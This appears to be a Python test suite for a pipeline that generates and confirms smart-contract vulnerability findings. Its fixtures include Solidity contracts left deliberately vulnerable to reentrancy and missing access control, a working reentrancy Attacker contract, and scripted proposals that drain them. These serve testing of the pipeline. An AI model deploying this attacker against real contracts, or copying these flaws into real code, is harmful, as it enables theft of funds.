"""Generated recipes: schema/validator gating, lock section, selection strata, and a full end-to-end
accept -> confirm -> labels run on locally written contracts (one reentrancy, one access-control, one that
must be skipped).

Run: AMASCA_REQUIRE_TOOLCHAIN=1 python -m unittest discover -s tests/blockchain -v
"""

import json
import shutil
import tempfile
import unittest
from pathlib import Path

from support import ROOT, gate  # noqa: F401

from verification.recipe import (AUTO_VALIDATOR, AUTO_VALIDATOR_V2, RecipeError, review_accepted,
                                  validate_recipe)
from verification import generate as G
from verification import lock as L
from pipeline.select_generated import select

GENROOT = ROOT / "artifacts" / "generated"

VAULT = """pragma solidity 0.8.28;
contract Vault {
  mapping(address => uint256) public credit;
  function donate(address to) public payable { credit[to] += msg.value; }
  function withdraw(uint256 amount) public {
    require(credit[msg.sender] >= amount);
    (bool ok, ) = msg.sender.call{value: amount}("");
    ok;
    unchecked { credit[msg.sender] -= amount; }
  }
}
"""
BANK = """pragma solidity 0.8.28;
contract Bank {
  address public owner;
  constructor() payable { owner = msg.sender; }
  receive() external payable {}
  function setOwner(address who) public { owner = who; }
  function withdrawAll() public { require(msg.sender == this.owner()); payable(owner).transfer(address(this).balance); }
}
"""
NOGETTER = """pragma solidity 0.8.28;
contract NoGetter {
  uint256 total;
  function withdraw() public { (bool ok,)=msg.sender.call{value:1}(""); ok; unchecked { total-=1; } }
}
"""
ATTACKER = """pragma solidity 0.8.28;
interface IVault { function donate(address to) external payable; function withdraw(uint256 amount) external; }
contract Attacker {
  IVault v; uint256 amt;
  constructor(address target) { v = IVault(target); }
  function attack() external payable { amt = msg.value; v.donate{value: msg.value}(address(this)); v.withdraw(amt); }
  receive() external payable { if (address(v).balance >= amt) { v.withdraw(amt); } }
}
"""


def _fenced(lang, body):
    return f"```{lang}\n{body}\n```"


def reentrancy_answer():
    p = {"schema": "amasca.proposal/v1", "property_id": "HONEST-DEPOSITOR-SOLVENCY-02", "description": "x",
         "steps": [{"op": "deploy", "source": "Attacker.sol", "contract": "Attacker", "args": ["$victim"],
                    "value_wei": "0"},
                   {"op": "call", "to": "$deployed:0", "function": "attack()", "args": [],
                    "value_wei": "1000000000000000000"}]}
    return _fenced("json", json.dumps(p)) + "\n" + _fenced("solidity", "// file: Attacker.sol\n" + ATTACKER)


def access_answer():
    p = {"schema": "amasca.proposal/v1", "property_id": "ACCESS-INTEGRITY-02", "description": "x",
         "steps": [{"op": "call", "to": "$victim", "function": "setOwner(address)", "args": ["$actor"]},
                   {"op": "call", "to": "$victim", "function": "withdrawAll()", "args": []}]}
    return _fenced("json", json.dumps(p))


# ---------------------------------------------------------------- unit (no toolchain)
class Schema(unittest.TestCase):
    def _recipe(self, reviewer, status, generated):
        r = {"schema": "amasca.recipe/v2", "template": "reentrancy-honest-solvency/v1",
             "finding_id": ("gen:" if generated else "case:") + "reentrancy:x:original",
             "family_id": "fam:generated:x", "property_id": "HONEST-DEPOSITOR-SOLVENCY-02",
             "target": {"source": "artifacts/generated/x/original.sol", "contract": "V", "solc": "0.8.28"},
             "accounts": {"deployer": 0, "honest_users": [1], "actor": 9},
             "actor_model": {"privilege": "unprivileged_eoa", "funding_wei": "1", "max_steps": 1,
                             "gas_per_tx": 1, "impersonation": False, "storage_edits": False,
                             "balance_edits": False, "node_management": False},
             "setup": [], "legitimate": {"kind": "steps", "steps": []},
             "review": {"status": status, "reviewer": reviewer}}
        if generated:
            r["generation"] = {"kind": "generated", "template": "reentrancy-honest-solvency/v1",
                               "generator_version": "generated-recipes-v1",
                               "corpus": {"source_id": "s", "split": "train", "family_id": "fam:generated:x"},
                               "inferences": {"x": 1}}
        return r

    def test_generated_accepts_v2_only(self):
        validate_recipe(self._recipe(AUTO_VALIDATOR_V2, "AUTO_VALIDATED", True))   # ok
        self.assertTrue(review_accepted({"status": "AUTO_VALIDATED", "reviewer": AUTO_VALIDATOR_V2},
                                        {"kind": "generated"}))
        # v1 validator on a generated recipe is rejected
        with self.assertRaises(RecipeError):
            validate_recipe(self._recipe(AUTO_VALIDATOR, "AUTO_VALIDATED", True))
        # v2 validator on a case recipe is rejected
        with self.assertRaises(RecipeError):
            validate_recipe(self._recipe(AUTO_VALIDATOR_V2, "AUTO_VALIDATED", False))

    def test_cross_validator_not_accepted(self):
        self.assertFalse(review_accepted({"status": "AUTO_VALIDATED", "reviewer": AUTO_VALIDATOR_V2}, None))
        self.assertFalse(review_accepted({"status": "AUTO_VALIDATED", "reviewer": AUTO_VALIDATOR},
                                         {"kind": "generated"}))

    def test_generated_finding_prefix(self):
        bad = self._recipe(AUTO_VALIDATOR_V2, "AUTO_VALIDATED", True)
        bad["finding_id"] = "case:reentrancy:x:original"
        with self.assertRaises(RecipeError):
            validate_recipe(bad)


class CategoryMap(unittest.TestCase):
    def test_map(self):
        self.assertEqual(G.category_for("reentrancy-eth", None), "reentrancy")
        self.assertEqual(G.category_for("reentrancy-benign", "SWC-107"), "reentrancy")
        self.assertEqual(G.category_for("suicidal", None), "access-control")
        self.assertEqual(G.category_for(None, "SWC-105"), "access-control")
        self.assertIsNone(G.category_for("naming-convention", None))
        self.assertIsNone(G.category_for("solc-version", "SWC-103"))


class LockGenerated(unittest.TestCase):
    def test_accepted_only(self):
        tmp = Path(tempfile.mkdtemp(prefix="genlock-"))
        self.addCleanup(shutil.rmtree, tmp, True)
        gd = tmp / "artifacts" / "generated" / "gen-abc"
        gd.mkdir(parents=True)
        (gd / "original.sol").write_text("x", encoding="utf-8")
        base = {"schema": "amasca.recipe/v2", "generation": {"kind": "generated"},
                "target": {"source": "artifacts/generated/gen-abc/original.sol"}}
        # UNREVIEWED -> not in the generated lock
        (gd / "recipe.json").write_text(json.dumps({**base, "review": {"status": "UNREVIEWED"}}), encoding="utf-8")
        self.assertEqual(L.accepted_generated_files(tmp), [])
        # AUTO_VALIDATED by v2 -> recipe + source are locked
        (gd / "recipe.json").write_text(
            json.dumps({**base, "review": {"status": "AUTO_VALIDATED", "reviewer": AUTO_VALIDATOR_V2}}),
            encoding="utf-8")
        files = L.accepted_generated_files(tmp)
        self.assertIn("artifacts/generated/gen-abc/recipe.json", files)
        self.assertIn("artifacts/generated/gen-abc/original.sol", files)


class Selection(unittest.TestCase):
    def _cands(self, n):
        return [{"source_id": f"s{i:03d}", "split": "train" if i % 3 else "validation",
                 "family_id": f"f{i}", "category": "reentrancy", "score": (n - i) / n,
                 "best_finding_id": f"fd{i}", "compiler": "0.8.28", "n_eligible": 1} for i in range(n)]

    def test_budget_strata_and_probabilities(self):
        res = select(self._cands(1000), budget=150, top_fraction=0.8, seed=7, model_id="C1")
        s = res["summary"]
        self.assertEqual(s["selected"], 150)
        self.assertEqual(s["rank_picks"], 120)
        self.assertEqual(s["exploration_picks"], 30)
        rank = [r for r in res["rows"] if r["stratum"] == "rank"]
        expl = [r for r in res["rows"] if r["stratum"] == "exploration"]
        self.assertTrue(all(r["selection_probability"] == 1.0 for r in rank))
        self.assertTrue(all(0 < r["selection_probability"] < 1 for r in expl))
        self.assertTrue(all(r["policy_version"] == "generated-selection-v1" for r in res["rows"]))
        # rank picks are the top 120 by score
        self.assertEqual({r["rank"] for r in rank}, set(range(1, 121)))

    def test_fewer_than_budget_takes_all(self):
        res = select(self._cands(20), budget=150, seed=7)
        self.assertTrue(res["summary"]["took_all"])
        self.assertEqual(res["summary"]["selected"], 20)
        self.assertTrue(all(r["stratum"] == "rank" for r in res["rows"]))

    def test_seed_is_deterministic(self):
        a = select(self._cands(500), budget=150, seed=5)
        b = select(self._cands(500), budget=150, seed=5)
        pick = lambda r: sorted(x["source_id"] for x in r["rows"] if x["stratum"] == "exploration")
        self.assertEqual(pick(a), pick(b))
        c = select(self._cands(500), budget=150, seed=6)
        self.assertNotEqual(pick(a), pick(c))


# ---------------------------------------------------------------- integration (toolchain)
@gate
class EndToEnd(unittest.TestCase):
    def setUp(self):
        self.tmp = Path(tempfile.mkdtemp(prefix="genrec-e2e-"))
        self.addCleanup(shutil.rmtree, self.tmp, True)
        self.gen_ids = []
        self.lock_bytes = L.LOCK_PATH.read_bytes()
        self.addCleanup(self._restore)
        for name, body in (("Vault.sol", VAULT), ("Bank.sol", BANK), ("NoGetter.sol", NOGETTER),
                           ("Attacker.sol", ATTACKER)):
            (self.tmp / name).write_text(body, encoding="utf-8")

    def _restore(self):
        L.LOCK_PATH.write_bytes(self.lock_bytes)
        for gid in self.gen_ids:
            shutil.rmtree(GENROOT / gid, ignore_errors=True)
        if GENROOT.is_dir() and not any(GENROOT.iterdir()):
            shutil.rmtree(GENROOT, ignore_errors=True)

    def _generate(self, name, category, fn, contract):
        res = G.generate((self.tmp / name).read_text(), category, fn, contract, source_id="sha256:test" + name,
                         split="train", finding_ids=[f"test:{category}"], out_root=GENROOT)
        self.gen_ids.append(res.gen_id)
        return res

    def test_skip_contract_has_reason_code(self):
        with self.assertRaises(G.GeneratorSkip) as cm:
            self._generate("NoGetter.sol", "reentrancy", "NoGetter.withdraw", "NoGetter")
        self.assertIn(cm.exception.code, ("NO_RECORDED_BALANCE_GETTER", "NO_DEPOSIT_FUNCTION"))

    def test_batch_accept_confirm_labels(self):
        from pipeline.batch_generated import run_generated_batch
        from agent.providers import MockProvider
        res_re = self._generate("Vault.sol", "reentrancy", "Vault.withdraw", "Vault")
        res_ac = self._generate("Bank.sol", "access-control", "Bank.setOwner", "Bank")
        answers = {res_re.gen_id: reentrancy_answer(), res_ac.gen_id: access_answer()}
        # one scripted response per (gen_id, seed): the mock replays the violating proposal
        def factory_for(gid):
            return lambda seed: MockProvider([answers[gid]])
        # run each generated recipe's batch separately so each uses its own scripted answer
        art = self.tmp / "art"
        for res in (res_re, res_ac):
            summary = run_generated_batch(
                f"gb-{res.gen_id}", [res.recipe_path.parent], seeds=(7, 2),
                provider_factory=factory_for(res.gen_id), artifacts_root=art,
                labels_root=art / f"labels-{res.gen_id}", build_labels=True)
            e = summary["entries"][0]
            self.assertTrue(e["accept"]["qualifies"], e["accept"])
            self.assertTrue(e["accept"]["confirm"], e)
            self.assertEqual(summary["labels"]["counts"]["by_label_value"]["POSITIVE"], 1)
            # the POSITIVE label is in the generated recipe's corpus split (train), not test
            by_split = summary["labels"]["counts"]["by_split"]
            self.assertIn("POSITIVE", by_split.get("train", {}))
            self.assertNotIn("test", by_split)

    def test_unaccepted_generated_never_confirms(self):
        from verification.attempt import run_attempt
        from agent.providers import MockProvider
        from pipeline.run import run as run_pipeline
        from agent.targets import generated_target
        res = self._generate("Vault.sol", "reentrancy", "Vault.withdraw", "Vault")
        tgt = generated_target(res.recipe_path)
        art = self.tmp / "unpinned"
        rep = run_pipeline(res.original_path, run_id="unpinned", provider=MockProvider([reentrancy_answer()]),
                           artifacts_root=art, targets=[tgt], top_k=5, generate=False)
        # the UNREVIEWED recipe runs but is never CONFIRMED (pending review at most)
        outcomes = [row["outcome"]["label"] for row in rep["rows"] if row["decision"] == "job"]
        self.assertTrue(outcomes)
        self.assertFalse(any(o.startswith("CONFIRMED") for o in outcomes), outcomes)


if __name__ == "__main__":
    unittest.main()
